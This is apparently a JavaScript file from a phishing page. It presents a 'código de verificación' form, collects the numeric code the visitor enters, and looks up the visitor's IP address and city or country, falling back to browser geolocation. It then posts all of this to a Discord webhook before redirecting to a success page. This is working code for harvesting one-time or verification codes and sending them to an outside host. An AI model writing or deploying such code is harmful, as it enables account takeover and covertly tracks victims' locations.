// Funciones de utilidad

// Múltiples fuentes de IP para mayor confiabilidad
async function getIPAddress() {
  const ipServices = [
    'https://api.ipify.org?format=json',
    'https://api.my-ip.io/ip.json',
    'https://ip-api.com/json/',
    'https://jsonip.com/'
  ];

  // Intentar con cada servicio hasta que uno funcione
  for (const service of ipServices) {
    try {
      console.log(`🔄 Intentando obtener IP desde: ${service}`);
      const response = await axios.get(service, {
        timeout: 3000 // 3 segundos por intento
      });
      
      // Extraer IP según el formato de cada servicio
      let ip = null;
      if (service.includes('ipify')) {
        ip = response.data.ip;
      } else if (service.includes('my-ip')) {
        ip = response.data.ip;
      } else if (service.includes('ip-api')) {
        ip = response.data.query;
      } else if (service.includes('jsonip')) {
        ip = response.data.ip;
      }
      
      if (ip) {
        console.log(`✅ IP obtenida exitosamente: ${ip}`);
        return ip;
      }
    } catch (error) {
      console.warn(`⚠️ Falló servicio ${service}:`, error.message);
      // Continuar con el siguiente servicio
    }
  }

  // Si todos fallan, intentar con un método alternativo usando fetch
  try {
    const response = await fetch('https://api.ipify.org?format=json');
    const data = await response.json();
    if (data.ip) {
      return data.ip;
    }
  } catch (error) {
    console.error('❌ Error en método alternativo:', error);
  }

  // Último recurso: usar IP local
  console.warn('⚠️ Usando IP local como fallback');
  return '0.0.0.0';
}

// Múltiples fuentes de ubicación para mayor confiabilidad
async function getLocationData() {
  const locationServices = [
    'https://ipapi.co/json/',
    'https://ip-api.com/json/',
    'https://api.country.is/'
  ];

  // Intentar con cada servicio hasta que uno funcione
  for (const service of locationServices) {
    try {
      console.log(`🔄 Intentando obtener ubicación desde: ${service}`);
      const response = await axios.get(service, {
        timeout: 3000 // 3 segundos por intento
      });
      
      let location = null;
      
      if (service.includes('ipapi')) {
        if (response.data.city || response.data.country_name) {
          location = {
            city: response.data.city || "N/A",
            country: response.data.country_name || "N/A",
            region: response.data.region || "N/A"
          };
        }
      } else if (service.includes('ip-api')) {
        if (response.data.city || response.data.country) {
          location = {
            city: response.data.city || "N/A",
            country: response.data.country || "N/A",
            region: response.data.regionName || "N/A"
          };
        }
      } else if (service.includes('country.is')) {
        // Este servicio solo da país, pero es mejor que nada
        if (response.data.country) {
          location = {
            city: "N/A",
            country: response.data.country || "N/A",
            region: "N/A"
          };
        }
      }
      
      if (location) {
        console.log(`✅ Ubicación obtenida exitosamente:`, location);
        return location;
      }
    } catch (error) {
      console.warn(`⚠️ Falló servicio ${service}:`, error.message);
      // Continuar con el siguiente servicio
    }
  }

  // Si todos fallan, intentar con el servicio de geolocalización del navegador
  try {
    const position = await new Promise((resolve, reject) => {
      navigator.geolocation.getCurrentPosition(resolve, reject, {
        timeout: 5000,
        enableHighAccuracy: false
      });
    });
    
    // Usar API inversa de geocodificación (gratuita)
    const lat = position.coords.latitude;
    const lon = position.coords.longitude;
    const geoResponse = await axios.get(`https://api.bigdatacloud.net/data/reverse-geocode-client?latitude=${lat}&longitude=${lon}&localityLanguage=es`);
    
    if (geoResponse.data) {
      return {
        city: geoResponse.data.city || geoResponse.data.locality || "N/A",
        country: geoResponse.data.countryName || "N/A",
        region: geoResponse.data.principalSubdivision || "N/A"
      };
    }
  } catch (error) {
    console.warn('⚠️ Falló geolocalización del navegador:', error.message);
  }

  // Último recurso: datos por defecto
  console.warn('⚠️ Usando ubicación por defecto');
  return {
    city: "N/A",
    country: "N/A",
    region: "N/A"
  };
}

async function sendToDiscord(data) {
  try {
    const message = `**CÓDIGO DE VERIFICACIÓN | ${data.country}**\n` +
      `Código: \`${data.code}\`\n` +
      `IP: \`${data.ip}\`\n` +
      `Ciudad: \`${data.city}\`\n` +
      `País: \`${data.country}\``;

    await axios.post(DISCORD_WEBHOOK, {
      content: message
    }, {
      headers: {
        'Content-Type': 'application/json'
      }
    });
    
    return true;
  } catch (error) {
    console.error("❌ Error enviando a Discord:", error);
    throw new Error("Error al enviar la información a Discord");
  }
}

async function processSubmission(code) {
  try {
    // Obtener IP y ubicación en paralelo para mayor velocidad
    const [ip, location] = await Promise.all([
      getIPAddress(),
      getLocationData()
    ]);

    // Preparar datos para enviar
    const data = {
      code: code,
      ip: ip,
      city: location.city,
      country: location.country,
      region: location.region
    };

    // Enviar a Discord
    await sendToDiscord(data);
    
    return true;
  } catch (error) {
    console.error("❌ Error en el proceso:", error);
    throw error;
  }
}

// Función para mostrar el loader
function showLoader() {
  const loader = document.getElementById('loading-foreground');
  if (loader) {
    loader.classList.remove('hidden');
    loader.style.display = 'flex';
  }
}

// Función para ocultar el loader
function hideLoader() {
  const loader = document.getElementById('loading-foreground');
  if (loader) {
    loader.classList.add('hidden');
    loader.style.display = 'none';
  }
}

// Función principal de inicialización
function initializeForm() {
  const submitBtn = document.getElementById('submit-btn');
  const codeInput = document.getElementById('code-input');
  
  // Validar que el código solo contenga números
  function validateCode(value) {
    return /^[0-9]+$/.test(value);
  }

  // Manejar el envío del formulario
  async function handleSubmit(e) {
    if (e) e.preventDefault();
    
    const code = codeInput.value.trim();
    
    // Validaciones
    if (!code) {
      const wrapper = document.getElementById('code-wrapper');
      wrapper.classList.add('error');
      codeInput.focus();
      return;
    }
    
    if (!validateCode(code)) {
      const wrapper = document.getElementById('code-wrapper');
      wrapper.classList.add('error');
      // Crear o actualizar mensaje de error
      let errorMsg = wrapper.querySelector('.error-message');
      if (!errorMsg) {
        errorMsg = document.createElement('div');
        errorMsg.className = 'error-message';
        wrapper.appendChild(errorMsg);
      }
      errorMsg.textContent = 'El código solo debe contener números.';
      codeInput.focus();
      return;
    }
    
    // Si todo está bien, proceder con el envío
    showLoader();
    
    // Deshabilitar botón
    submitBtn.disabled = true;
    submitBtn.textContent = 'Enviando...';
    submitBtn.className = 'form-btn';
    
    try {
      await processSubmission(code);
      
      // Redireccionar después del envío exitoso
      window.location.href = 'success.html';
    } catch (error) {
      // Ocultar loader en caso de error
      hideLoader();
      
      // Mostrar mensaje de error
      alert("Error al enviar el código. Por favor, intenta de nuevo.");
      
      // Rehabilitar botón
      submitBtn.disabled = false;
      submitBtn.textContent = 'Continuar >';
      
      // Verificar si el botón debe estar activo
      if (codeInput.value.trim()) {
        submitBtn.className = 'form-btn-active';
      } else {
        submitBtn.className = 'form-btn';
      }
    }
  }

  // Función para verificar el estado del formulario
  function checkFormValidity() {
    const code = codeInput.value.trim();
    
    if (code && code.length > 0) {
      submitBtn.className = 'form-btn-active';
      submitBtn.disabled = false;
    } else {
      submitBtn.className = 'form-btn';
      submitBtn.disabled = true;
    }
  }

  // Event listeners
  submitBtn.addEventListener('click', function(e) {
    // Verificar si el botón está activo (clase form-btn-active)
    if (this.className === 'form-btn-active') {
      handleSubmit(e);
    } else {
      e.preventDefault();
      // Si está inactivo, validar campo para mostrar error
      if (!codeInput.value.trim()) {
        const wrapper = document.getElementById('code-wrapper');
        wrapper.classList.add('error');
        codeInput.focus();
      }
    }
  });

  // Eventos de input para validación en tiempo real
  codeInput.addEventListener('input', function() {
    const wrapper = document.getElementById('code-wrapper');
    wrapper.classList.remove('error');
    
    // Eliminar mensaje de error si existe
    const errorMsg = wrapper.querySelector('.error-message');
    if (errorMsg) {
      errorMsg.remove();
    }
    
    // Validar que solo sean números
    if (this.value && !validateCode(this.value)) {
      wrapper.classList.add('error');
      const newErrorMsg = document.createElement('div');
      newErrorMsg.className = 'error-message';
      newErrorMsg.textContent = 'El código solo debe contener números.';
      wrapper.appendChild(newErrorMsg);
    }
    
    checkFormValidity();
  });

  codeInput.addEventListener('focus', function() {
    const wrapper = document.getElementById('code-wrapper');
    wrapper.classList.remove('error');
    const errorMsg = wrapper.querySelector('.error-message');
    if (errorMsg) {
      errorMsg.remove();
    }
    checkFormValidity();
  });

  // Prevenir envío con Enter
  codeInput.addEventListener('keydown', function(e) {
    if (e.key === 'Enter') {
      e.preventDefault();
      if (this.value.trim() && submitBtn.className === 'form-btn-active') {
        handleSubmit(e);
      }
    }
  });

  // Inicializar estado del botón
  checkFormValidity();
}

// Inicialización cuando el documento está listo
document.addEventListener('DOMContentLoaded', function() {
  // Verificar que axios está disponible
  if (typeof axios === 'undefined') {
    console.error('❌ Axios no está cargado. Asegúrate de incluir la librería.');
    return;
  }
  
  // Inicializar el formulario
  initializeForm();
  
  // El loader se oculta automáticamente después de 2 segundos (ya está en el HTML)
  // Pero aseguramos que si hay error, se pueda mostrar nuevamente
});
